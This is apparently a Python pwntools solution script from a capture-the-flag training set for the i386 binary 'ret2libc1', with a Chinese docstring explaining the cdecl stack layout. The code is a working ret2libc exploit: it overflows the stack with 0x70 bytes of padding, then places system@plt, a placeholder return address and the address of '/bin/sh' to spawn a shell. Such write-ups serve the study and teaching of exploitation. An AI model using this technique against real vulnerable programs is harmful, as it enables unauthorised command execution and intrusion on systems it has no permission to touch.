"""ret2libc1：程序里有 system@plt，.rodata 里有 "/bin/sh"，直接拼 system 的栈帧。

目标
    ret/ret2libc1（i386，checksec：NX on / no canary / no PIE）

要素
    system@plt = 0x08048460
    "/bin/sh"  = 0x08048720（在 .rodata 里，secure() 只把它旁边的字符串给了 system）

利用思路
    IA-32 走 cdecl：参数放在栈上，返回地址之下依次是 [ret][arg0][arg1]...
    覆盖 main() 的返回地址为 system@plt 后，system 把「返回地址上面一格」
    当成自己的第一个参数，所以栈要摆成：
        [system@plt] [占位返回地址] ["/bin/sh" 地址]
    system 并不关心自己是被 call 进来的还是被 ret 进来的，
    它只按 cdecl 约定去读 [esp+4]。
    栈偏移同其他题：0x6c + 4 = 0x70。
"""

from __future__ import annotations

from pwn import flat

from ..common import finish, start

OFFSET = 0x70

SYSTEM_PLT = 0x08048460
BINSH = 0x08048720

RET_PLACEHOLDER = 0xDEADBEEF  # system 返回后的去处，拿到 shell 后不再关心


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        SYSTEM_PLT,
        RET_PLACEHOLDER,
        BINSH,
    )


def main(commands: list[str] | None = None) -> None:
    io = start("ret2libc1")
    io.recvuntil(b"RET2LIBC >_<\n")
    io.sendline(payload())
    finish(io, commands)
